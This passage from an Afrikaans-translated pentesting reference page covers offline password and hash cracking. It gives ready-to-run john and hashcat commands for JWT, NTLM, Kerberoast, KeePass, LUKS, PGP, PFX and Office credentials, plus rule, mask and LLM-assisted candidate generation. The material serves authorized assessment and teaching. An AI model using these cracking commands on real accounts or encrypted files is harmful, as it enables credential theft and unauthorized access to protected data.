python jwt2john.py eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJkYXRhIjoie1widXNlcm5hbWVcIjpcImFkbWluXCIsXCJyb2xlXCI6XCJhZG1pblwifSJ9.8R-KVuXe66y_DXVOVgrEqZEoadjBnpZMNbLGhM8YdAc > jwt.john
john jwt.john #It does not work with Kali-John
```

### <span class="translation-source-anchor" id="ntlm-cracking"></span>NTLM-kraakwerk

```bash
Format:USUARIO:ID:HASH_LM:HASH_NT:::
john --wordlist=/usr/share/wordlists/rockyou.txt --format=NT file_NTLM.hashes
hashcat -a 0 -m 1000 --username file_NTLM.hashes /usr/share/wordlists/rockyou.txt --potfile-path salida_NT.pot
```

### KeePass

```bash
sudo apt-get install -y kpcli #Install keepass tools like keepass2john
keepass2john file.kdbx > hash #The keepass is only using password
keepass2john -k <file-password> file.kdbx > hash # The keepass is also using a file as a needed credential
#The keepass can use a password and/or a file as credentials, if it is using both you need to provide them to keepass2john
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

### <span class="translation-source-anchor" id="keberoasting"></span>Kerberoasting

```bash
john --format=krb5tgs --wordlist=passwords_kerb.txt hashes.kerberoast
hashcat -m 13100 --force -a 0 hashes.kerberoast passwords_kerb.txt
./tgsrepcrack.py wordlist.txt 1-MSSQLSvc~sql01.medin.local~1433-MYDOMAIN.LOCAL.kirbi
```

### <span class="translation-source-anchor" id="lucks-image"></span>LUKS-beeld

#### <span class="translation-source-anchor" id="method-1"></span>Metode 1

Installeer: [https://github.com/glv2/bruteforce-luks](https://github.com/glv2/bruteforce-luks)

```bash
bruteforce-luks -f ./list.txt ./backup.img
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

#### <span class="translation-source-anchor" id="method-2"></span>Metode 2

```bash
cryptsetup luksDump backup.img #Check that the payload offset is set to 4096
dd if=backup.img of=luckshash bs=512 count=4097 #Payload offset +1
hashcat -m 14600 -a 0 luckshash  wordlists/rockyou.txt
cryptsetup luksOpen backup.img mylucksopen
ls /dev/mapper/ #You should find here the image mylucksopen
mount /dev/mapper/mylucksopen /mnt
```

Nog ’n LUKS-BF-tutoriaal: [http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1](http://blog.dclabs.com.br/2020/03/bruteforcing-linux-disk-encription-luks.html?m=1)

### MySQL

```bash
#John hash format
<USERNAME>:$mysqlna$<CHALLENGE>*<RESPONSE>
dbuser:$mysqlna$112233445566778899aabbccddeeff1122334455*73def07da6fba5dcc1b19c918dbd998e0d1f3f9d
```

### <span class="translation-source-anchor" id="pgpgpg-private-key"></span>PGP/GPG-private sleutel

```bash
gpg2john private_pgp.key #This will generate the hash and save it in a file
john --wordlist=/usr/share/wordlists/rockyou.txt ./hash
```

### Cisco

<figure><img src="../images/image (663).png" alt=""><figcaption></figcaption></figure>

### <span class="translation-source-anchor" id="dpapi-master-key"></span>DPAPI-meestersleutel

Gebruik [https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py](https://github.com/openwall/john/blob/bleeding-jumbo/run/DPAPImk2john.py) en dan john

### <span class="translation-source-anchor" id="open-office-pwd-protected-column"></span>Open Office-wagwoordbeskermde kolom

As jy ’n xlsx-lêer het met ’n kolom wat deur ’n wagwoord beskerm word, kan jy dit ontsluit:

- **Laai dit na Google Drive op** en die wagwoord sal outomaties verwyder word
- Om dit **handmatig** te **verwyder**:

```bash
unzip file.xlsx
grep -R "sheetProtection" ./*
# Find something like: <sheetProtection algorithmName="SHA-512"
hashValue="hFq32ZstMEekuneGzHEfxeBZh3hnmO9nvv8qVHV8Ux+t+39/22E3pfr8aSuXISfrRV9UVfNEzidgv+Uvf8C5Tg" saltValue="U9oZfaVCkz5jWdhs9AA8nA" spinCount="100000" sheet="1" objects="1" scenarios="1"/>
# Remove that line and rezip the file
zip -r file.xls .
```

### <span class="translation-source-anchor" id="pfx-certificates"></span>PFX-sertifikate

```bash
# From https://github.com/Ridter/p12tool
./p12tool crack -c staff.pfx -f /usr/share/wordlists/rockyou.txt
# From https://github.com/crackpkcs12/crackpkcs12
crackpkcs12 -d /usr/share/wordlists/rockyou.txt ./cert.pfx
```

## <span class="translation-source-anchor" id="tools"></span>Gereedskap

**Hash-voorbeelde:** [https://openwall.info/wiki/john/sample-hashes](https://openwall.info/wiki/john/sample-hashes)

### <span class="translation-source-anchor" id="hash-identifier"></span>Hash-identifiseerder

```bash
hash-identifier
> <HASH>
```

### <span class="translation-source-anchor" id="wordlists-1"></span>Woordlyste

- **Rockyou**
- [**Probable-Wordlists**](https://github.com/berzerk0/Probable-Wordlists)
- [**Kaonashi**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/wordlists)
- [**Seclists - Wagwoorde**](https://github.com/danielmiessler/SecLists/tree/master/Passwords)

### <span class="translation-source-anchor" id="wordlist-generation-tools"></span>**Gereedskap vir woordlysgenerering**

- [**kwprocessor**](https://github.com/hashcat/kwprocessor): Gevorderde sleutelbordpatroongenerator met konfigureerbare basissleutels, sleutelborduitleg en roetes.

```bash
kwp64.exe basechars\custom.base keymaps\uk.keymap routes\2-to-10-max-3-direction-changes.route -o D:\Tools\keywalk.txt
```

### <span class="translation-source-anchor" id="john-mutation"></span>John-mutasie

Lees _**/etc/john/john.conf**_ en stel dit op

```bash
john --wordlist=words.txt --rules --stdout > w_mutated.txt
john --wordlist=words.txt --rules=all --stdout > w_mutated.txt #Apply all rules
```

### Hashcat

#### <span class="translation-source-anchor" id="hashcat-attacks"></span>Hashcat-aanvalle

- **Woordlysaanval** (`-a 0`) met reëls

**Hashcat** kom reeds met ’n **lêergids wat reëls bevat** , maar jy kan [**ander interessante reëls hier vind**](https://github.com/kaonashi-passwords/Kaonashi/tree/master/rules).

```
hashcat.exe -a 0 -m 1000 C:\Temp\ntlm.txt .\rockyou.txt -r rules\best64.rule
```

#### <span class="translation-source-anchor" id="explain-and-profile-rule-files"></span>Verduidelik en profileer reëllêers

Hashcat-reëls voer opkodes van links na regs uit. Dit is maklik om verkeerd te lees wanneer bewerkings op posisie nul plaasvind: `^e ^h ^t` voeg `e` vooraan, dan `h`, dan `t`, en verander dus `password` in `thepassword`. Substitusies is hooflettergevoelige greepvergelykings, dus doen ’n reël soos `sa@` niks aan ’n hoofletter-`A` nie. Toets onbekende reëls teen verteenwoordigende basiswoorde in kleinletters, hoofletters en gemengde hoof- en kleinletters voordat jy GPU-tyd daaraan bestee.<sup>[[6]](#references)[[9]](#references)</sup>

[HashcatRosetta](https://github.com/bandrel/HashcatRosetta) kan elke tussentydse kandidaat wys en die opkodeverspreiding van ’n volledige reëllêer opsom. Statiese opkodetellings wys of ’n lêer hoofsaaklik karakters aanheg, vooraan voeg, vervang of afkap. Dit bewys nie dat ’n reël ’n wagwoord sal kraak nie, maar help om ’n reëlstel te kies wat by die waargenome wagwoordpatrone van die teikenpopulasie pas.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
uv tool install git+https://github.com/bandrel/HashcatRosetta.git
hashcat-rosetta --explain '^e ^h ^t' --baseword password
hashcat-rosetta rules.rule --analyze-rules
```

#### <span class="translation-source-anchor" id="reduce-redundant-rules-with-debug-logs"></span>Verminder oorbodige reëls met ontfoutingslogboeke

Hashcat se ontfoutingsmodus teken reëltransformasies apart van gewone status- en resultaatuitset aan. Modus `4` skryf `baseword:rule:candidate`; modus `5` voeg die bronwoordelys by. Stel altyd `--debug-file` uitdruklik in. Andersins maak Hashcat `hashcat.debugfile` in sy profielgids oop, en deur stdout te herlei, word die konsole-uitvoer vasgelê eerder as hierdie rekords. Ontfoutingslêers word in byvoegmodus oopgemaak, dus moet jy ’n ou lêer verwyder of roteer voordat jy ’n nuwe meting doen, en dit beveilig omdat dit basiswoorde en kandidate in gewone teks bevat.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

```bash
rm -f debug.txt
hashcat -m 1000 -a 0 --debug-mode 5 --debug-file debug.txt \
  -r rules.rule hashes.txt wordlist.txt
hashcat-rosetta debug.txt --rules --metric candidates --top 25
hashcat-rosetta debug.txt --basewords --detail
hashcat-rosetta debug.txt --wordlists --detail
hashcat-rosetta debug.txt --export report.json --format json
```

Gebruik `frequency` om die reëls te vind wat die meeste toegepas word, `basewords` om die dekking van unieke invoer te meet, en `candidates` om unieke uitsette te tel. Kandidaatrangskikking is gewoonlik die beste beginpunt om in te kort, omdat ’n reël wat gereeld toegepas word steeds baie invoere na duplikaatkandidate kan laat saamval. Kopieer die reëls met die hoogste waarde na ’n kleiner lêer, voer dit weer teen die oorblywende hashes uit en vergelyk die verslae tussen uitvoerings. Modus `5` wys ook of elke bronwoordelys nuttige basiswoorde bydra; dwing ontleding af met `--debug-mode 4` of `--debug-mode 5` wanneer dubbelpunte in die data outomatiese opsporing dubbelsinnig maak.<sup>[[6]](#references)[[9]](#references)</sup>

- **Woordelyskombineerder** -aanval

Dit is moontlik om **2 woordelyste in 1 te kombineer** met hashcat.\
As lys 1 die woord **"hello"** bevat het en die tweede lys 2 reëls met die woorde **"world"** en **"earth"** bevat het. Die woorde `helloworld` en `helloearth` sal gegenereer word.

```bash
# This will combine 2 wordlists
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt

# Same attack as before but adding chars in the newly generated words
# In the previous example this will generate:
## hello-world!
## hello-earth!
hashcat.exe -a 1 -m 1000 C:\Temp\ntlm.txt .\wordlist1.txt .\wordlist2.txt -j $- -k $!
```

#### <span class="translation-source-anchor" id="grammar-driven-combinator-attacks-encrypted-office-example"></span>Grammatika-gedrewe kombineerderaanvalle (voorbeeld met ’n geënkripteerde Office-dokument)

’n Wagwoord kan lank wees en verskeie karakterklasse bevat, maar steeds ’n klein **effektiewe soekruimte** hê wanneer dit ’n bekende grammatika volg. Vir ’n geënkripteerde Office-dokument wat tydens ’n gemagtigde assessering verkry is, onttrek `office2john.py` die wagwoordverifikasierekord; dit maak plaaslike raaiwerk moontlik sonder aanlyn uitsluitings, beperking van pogings of MFA. Dit omseil nie die dokumentenkripsie nie.<sup>[[2]](#references)[[5]](#references)</sup>

Verwyder die lêernaamveld wat John vooraan plaas, sodat Hashcat slegs die verifikasiedata ontvang:<sup>[[2]](#references)</sup>

```bash
python3 /path/to/office2john.py secrets.xlsx | sed 's/^[^:]*://' > office.hash
head -c 40 office.hash; echo
```

Kies `-m` uit die onttrekte voorvoegsel eerder as uit die lêeruitbreiding. Hashcat koppel `$office$*2007*`, `$office$*2010*` en `$office$*2013*` aan modusse `9400`, `9500` en `9600`; verouderde `$oldoffice$0/$1`- en `$oldoffice$3/$4`-rekords gebruik onderskeidelik modusse `9700` en `9800`.<sup>[[3]](#references)</sup>

As inligting uit hergebruikte wagwoorde, beleide, wenke of mense wat die gebruiker ken, ’n grammatika soos `<word><number><optional !><word>` onthul, materialiseer die onafhanklik telbare voorvoegsel as die linkerwoordeboek. Hierdie voorbeeld toets getalle van `0` tot `99`; vervang die reeks en transformasies met bewyse uit die assessering.<sup>[[5]](#references)</sup>

```bash
while IFS= read -r word; do
  for number in $(seq 0 99); do
    printf '%s%s\n%s%s!\n' "$word" "$number" "$word" "$number"
  done
done < words.txt > wordsAndNumbers.txt
```

Hashcat-aanvalmodus `1` voeg elke reël van die regterwoordeboek by elke reël van die linkerwoordeboek, dus lewer lêers met `L` en `R` reëls `L × R` kandidate voordat enige reëls toegepas word. Die volgende opdrag is spesifiek vir ’n verouderde `$oldoffice$3/$4`-rekord; verander die modus vir ander Office-formate.<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
hashcat -m 9800 -a 1 office.hash wordsAndNumbers.txt english-88k-upper.txt
```

Hierdie voorverwerkingspatroon kan na ander vanlyn verifieerbare formate veralgemeen word: tel slegs aanneemlike hooflettergebruik, datums, skeidingstekens, syfers of leestekens vir een komponent, en kombineer dit dan met die oorblywende komponent in plaas daarvan om die nominale volle lengte met brute force te probeer kraak.<sup>[[4]](#references)[[5]](#references)</sup>

- **Maskeraanval** (`-a 3`)

```bash
# Mask attack with simple mask
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt ?u?l?l?l?l?l?l?l?d

hashcat --help #will show the charsets and are as follows
? | Charset
===+=========
l | abcdefghijklmnopqrstuvwxyz
u | ABCDEFGHIJKLMNOPQRSTUVWXYZ
d | 0123456789
h | 0123456789abcdef
H | 0123456789ABCDEF
s | !"#$%&'()*+,-./:;<=>?@[\]^_`{|}~
a | ?l?u?d?s
b | 0x00 - 0xff

# Mask attack declaring custom charset
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt -1 ?d?s ?u?l?l?l?l?l?l?l?1
## -1 ?d?s defines a custom charset (digits and specials).
## ?u?l?l?l?l?l?l?l?1 is the mask, where "?1" is the custom charset.

# Mask attack with variable password length
## Create a file called masks.hcmask with this content:
?d?s,?u?l?l?l?l?1
?d?s,?u?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?1
?d?s,?u?l?l?l?l?l?l?l?l?1
## Use it to crack the password
hashcat.exe -a 3 -m 1000 C:\Temp\ntlm.txt .\masks.hcmask
```

#### <span class="translation-source-anchor" id="validate-hcmask-files-before-a-run"></span>Valideer `.hcmask`-lêers voor ’n lopie

’n Misvormde reël kan tussen geldige maskers onopgemerk bly, dus valideer die volledige lêer en die beraamde sleutelruimte voordat jy die aanval begin. HashcatRosetta meld die reël wat misluk en gee ’n nie-nul-status terug wanneer enige masker ongeldig is, wat dié kontrole geskik maak vir skrifte of CI.<sup>[[6]](#references)[[9]](#references)</sup>

```bash
hashcat-rosetta masks.hcmask --verify-masks
```

Moenie masker­lêers met generiese CSV- of teksontleders normaliseer nie. Hashcat ondersteun pasgemaakte karakterstelle `?1` tot `?8`, behandel `#` slegs as ’n kommentaar wanneer dit die eerste greep is, en verwyder terugskuinsstreep-ontsnappings in een stap voordat dit `?`-tokens interpreteer. Daarom is voorste witspasie voor `#` mask data, en ontsnapping kan verander of ’n reeks ’n letterlike waarde of ’n karakterstel-token is.<sup>[[6]](#references)[[9]](#references)</sup>

- Woordelys + masker (`-a 6`) / masker + woordelys (`-a 7`)-aanval

```bash
# Mask numbers will be appended to each word in the wordlist
hashcat.exe -a 6 -m 1000 C:\Temp\ntlm.txt \wordlist.txt ?d?d?d?d

# Mask numbers will be prepended to each word in the wordlist
hashcat.exe -a 7 -m 1000 C:\Temp\ntlm.txt ?d?d?d?d \wordlist.txt
```

#### <span class="translation-source-anchor" id="target-trained-hashcat-passes-with-hate_crack"></span>Teikenopgeleide Hashcat-lopies met hate_crack

[hate_crack](https://github.com/trustedsec/hate_crack) orkestreer plaaslike Hashcat-lopies nadat jy ’n hash-lêer het en die Hashcat-modus daarvan ken. Hashcat self moet afsonderlik geïnstalleer word. Kloon met submodules, voer `make` uit en begin dan ’n interaktiewe sessie; die voorbeeldmodus `1000` is NTLM, nie ’n universele verstekwaarde nie. Bestaande klone benodig `git submodule update --init --recursive` voordat die PCFG- en PRINCE-LING-opsies gebruik word.<sup>[[13]](#references)[[14]](#references)</sup>

```bash
git clone --recurse-submodules https://github.com/trustedsec/hate_crack.git
cd hate_crack
make
hate_crack hashes.txt 1000
```

**Leer ’n grammatika uit herwonne gewone teks.** Voer ’n aanvanklike woordelys-/reëlpas uit en lei dan `pcfg_cracker` op teikenrelevante gewone teks op. Stel `pcfgRuleset` in `config.json` op die opgeleide reëlstel en kies PCFG (kieslys `20`) om waarskynlike strukture na Hashcat te stroom, of PRINCE-LING (`21`) om ’n grammatika-geleide PRINCE-basislys saam te stel. Beperk die twee genereerders met `pcfgMaxCandidates` en `pcfgPrinceLingMaxCandidates`; hate_crack lei nie die grammatika namens jou op nie. PCFG leer die waarskynlikheid van strukture soos basiswoord plus syfers en simbole, anders as die vaste grammatika in die [kombinator-voorbeeld](#grammar-driven-combinator-attacks-encrypted-office-example).<sup>[[10]](#references)[[13]](#references)[[14]](#references)</sup>

```bash
cd pcfg_cracker
python3 trainer.py -t ../target-plaintexts.txt -r TARGET
cd ..
# Set pcfgRuleset to TARGET in config.json, then select 20 or 21.
hate_crack hashes.txt 1000
```

**Lei reëls af vanaf bekende wagwoorde.** Spoonman (kieslys `22`) neem ’n gewone tekskorpus, insluitend die huidige sessie se nie-leë `.out`-lêer, en lei kleinletterbasiswoorde plus Hashcat-reëls af wat die waargenome wagwoorde rekonstrueer. Dit rangskik reëls volgens die aantal korpuswagwoorde wat hulle reproduseer. Begin met die boonste vlak wat 50% dekking bied en brei dit slegs uit as die bykomende sleutelruimte geregverdig is; kombineer afgeleide basiswoorde met ander toepaslike woordlyste wanneer die ontbrekende stam, eerder as die mutasie, die dekking beperk. Hashcat aanvaar hoogstens 31 funksies per reël, en sy posisie-alfabet spreek slegs indekse `0`–`35` aan; Spoonman gebruik ’n letterlike basiswoord en ’n geenbewerking-reël wanneer ’n wagwoord nie geënkodeer kan word nie. Baie groot korpusse kan die limiet van sy geheuebeperkte teller bereik; lees dus die gerapporteerde dekking eerder as om volle rekonstruksie te aanvaar. Sien [Hoe Hashcat-reëls werk](#explain-and-profile-rule-files) voordat jy die uitvoer onafhanklik hergebruik.<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

**Kies ’n genereerder volgens die beskikbare bewyse.** OMEN (`13`) lei ’n karakteroorgangsmodel uit ’n wagwoordlys op en lys kandidate in waarskynlikheidsvolgorde, met ’n limiet van `omenMaxCandidates`. Markov-bruteforce (`15`) kan eerder ’n `.hcstat2`-tabel uit die huidige `.out`-krake of ’n gekose lys bou en ’n inkrementele lengtereeks toets. Wanneer teikeninligting prosa eerder as wagwoorde is, voer N-gram (`16`) ’n korpus, insluitend gzip-invoer, aan `ngramX.bin`; die verstekgroepgrootte is drie. Dit is alternatiewe, nie drie kopieë van dieselfde kandidaatlys nie.<sup>[[11]](#references)[[13]](#references)[[14]](#references)</sup>

**Brei slegs klein, geloofwaardige poele uit.** Permutation (`17`) herrangskik elke karakter in elke invoerwoord, dus lewer selfs een woord van agt karakters `8!` rangskikkings. Combipow (`19`) lewer nie-leë deelversamelingskombinasies uit ’n kort poel wagfrasewoorde; `-s` voeg spasies in, en die hulpmiddel verwerp meer as 63 invoerreëls. Combinator (`6`) kan verskeie woordlyste met skeidingstekens saamvoeg via `--sepFill`; gewone aaneenvoeging van twee lyste word hierbo deur die [inheemse Hashcat-kombineerder](#hashcat-attacks) gedek.<sup>[[13]](#references)[[14]](#references)</sup>

**Begroot vir terugvoer-aanvalle.** Fingerprint (`5`) brei nuut gekraakte wagwoorde iteratief uit met toenemende fragmentlengtes, eerder as om die hele korpus elke rondte weer uit te brei; die drempel vir kombinasiesleutelruimte slaan ’n te groot `-a 1`-lopie oor. Hybrid (`7`) probeer goedkoper `?s?d`-versierings voor breër `?a`-voorvoegsel-/agtervoegselmaskers, met `hcatHybridMaxRuntime` wat die looptyd beperk. Dit is belangrik omdat die koste van ’n hibriedlopie die woordlysgrootte vermenigvuldig met die maskerruimte is; ’n breë masker teen ’n groot lys kan dus die aanvanklike lopies verdwerg.<sup>[[13]](#references)[[14]](#references)</sup>

**Genereer kandidate uit herwonne wagwoorde met ’n plaaslike LLM.** Nadat ’n aanvanklike lopie ’n nie-leë `<hashfile>.out` opgelewer het, kan hate_crack se LLM-aanval (hoofkieslys `12`, **Gekraakte wagwoorde** -subkieslys `3`) teikenspesifieke basiswoorde aflei, jaartalle, agtervoegsels en hooflettergebruik, en dan nuwe kandidate aan Hashcat voorlê. Klein korpusse kan herwonne gewone tekswagwoorde in die model se prompt insluit; groter korpusse word eerder tot statistieke opgesom. Dit veralgemeen waargenome konvensies eerder as om slegs die vaste [reëls](#explain-and-profile-rule-files) of [maskers](#hashcat-attacks) hierbo te herhaal.<sup>[[13]](#references)[[14]](#references)</sup>

Stel ’n reeds beskikbare plaaslike Ollama-model op in hate_crack se `.env`; dit laai nie die model outomaties af nie. `OLLAMA_NO_CLOUD=true` verwerp wolk-gemerkte modelle en afgeleë eindpuntadresse. ’n Plaaslike gasheer-eindpunt alleen is onvoldoende: Ollama kan ’n `-cloud`-model op afstand as instaanbediener laat loop, en prompts kan herwonne gewone tekswagwoorde of korpusstatistieke bevat. Hierdie instelling laat steeds eindpunte op private netwerke toe en kan nie ’n vervoer-instaanbediener uitsluit nie; verifieer dus die afleidingsroete voordat jy kliëntdata stuur.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

```dotenv
LLM_BACKEND=ollama
OLLAMA_HOST=localhost:11434
OLLAMA_MODEL=qwen3:4b-instruct
OLLAMA_NO_CLOUD=true
```

```bash
hate_crack hashes.txt 1000
# Select 12 (LLM Attack), then 3 (Cracked passwords).
```

Vergelyk die kandidaatopbrengs met goedkoper reël-, masker- en teikengeoefende lopies voordat jy ’n groter begroting toeken. Die model genereer raaiskote; Hashcat toets hulle steeds teen die hashes.<sup>[[13]](#references)[[14]](#references)</sup>

#### <span class="translation-source-anchor" id="hashcat-modes"></span>Hashcat-modusse

```bash
hashcat --example-hashes | grep -B1 -A2 "NTLM"
```

Kraak van Linux-hashes - /etc/shadow-lêer

```
 500 | md5crypt $1$, MD5(Unix)                          | Operating-Systems
3200 | bcrypt $2*$, Blowfish(Unix)                      | Operating-Systems
7400 | sha256crypt $5$, SHA256(Unix)                    | Operating-Systems
1800 | sha512crypt $6$, SHA512(Unix)                    | Operating-Systems
```

Kraak van Windows-hashes

```
3000 | LM                                               | Operating-Systems
1000 | NTLM                                             | Operating-Systems
```

Kraak van algemene toepassingshashes

```
  900 | MD4                                              | Raw Hash
    0 | MD5                                              | Raw Hash
 5100 | Half MD5                                         | Raw Hash
  100 | SHA1                                             | Raw Hash
10800 | SHA-384                                          | Raw Hash
 1400 | SHA-256                                          | Raw Hash
 1700 | SHA-512                                          | Raw Hash
```



## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Binne GoBruteforcer: KI-gegenereerde bedienerstandaardinstellings, swak wagwoorde en kripto-gefokusde veldtogte](https://research.checkpoint.com/2026/inside-gobruteforcer-ai-generated-server-defaults-weak-passwords-and-crypto-focused-campaigns/)
- [2] [Bronkode vir John the Ripper se `office2john.py`-omsetter](https://github.com/openwall/john/blob/bleeding-jumbo/run/office2john.py)
- [3] [Hashcat-voorbeeldhashes en Microsoft Office-modusse](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [4] [Hashcat-kombineerderaanval](https://hashcat.net/wiki/doku.php?id=combinator_attack)
- [5] [Boedelbeplanning van geloofsbriewe](https://pentestpartners.com/security-blog/estate-planning-of-credentials)
- [6] [HashcatRosetta-bewaarplek](https://github.com/bandrel/HashcatRosetta)
- [7] [Hashcat-foutopsporingslêerimplementering](https://github.com/hashcat/hashcat/blob/master/src/debugfile.c)
- [8] [Hashcat-opdragreël-hulp](https://github.com/hashcat/hashcat/blob/master/docs/hashcat-help.md)
- [9] [HashcatRosetta: Lees die Rosetta-steen van wagwoordkraking](https://trustedsec.com/blog/hashcatrosetta-reading-the-rosetta-stone-of-password-cracking)
- [10] [PCFG Cracker-bewaarplek en gebruik](https://github.com/lakiw/pcfg_cracker)
- [11] [OMEN-bewaarplek en gebruikersgids](https://github.com/RUB-SysSec/OMEN)
- [12] [Spoonman se oorspronklike kwessie en ontwerp vir reëlafleiding](https://github.com/trustedsec/hate_crack/issues/169)
- [13] [hate_crack-bewaarplek en aanvalsdokumentasie](https://github.com/trustedsec/hate_crack)
- [14] [Wat is nuut in hate_crack sedert 2.0](https://trustedsec.com/blog/whats-new-in-hate-crack-since-2-0)
- [15] [hate_crack LLM-bestemmingsbeleid](https://github.com/trustedsec/hate_crack/blob/main/hate_crack/llm.py)
- [16] [bkcrack-gebruik](https://github.com/kimci86/bkcrack/blob/master/readme.md)
- [17] [bkcrack-tutoriaal met bekende teks](https://github.com/kimci86/bkcrack/blob/master/example/tutorial.md)
- [18] [BruteSpray-bewaarplek en gebruik](https://github.com/x90skysn3k/brutespray)
- [19] [bruter-bewaarplek en gebruik](https://github.com/vflame6/bruter)
- [20] [Cobalt Strike-gebruikersgids: Begin die Team Server](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics/welcome_starting-cs-team-server.htm)
- [21] [Neo4j-konfigurasie-instellings: `dbms.security.auth_max_failed_attempts` en `dbms.security.auth_lock_time`](https://neo4j.com/docs/operations-manual/current/configuration/configuration-settings/#config_dbms.security.auth_max_failed_attempts)
- [22] [Vault-gebruikersuitsluiting](https://developer.hashicorp.com/vault/docs/concepts/user-lockout)
{{#include ../banners/hacktricks-training.md}}
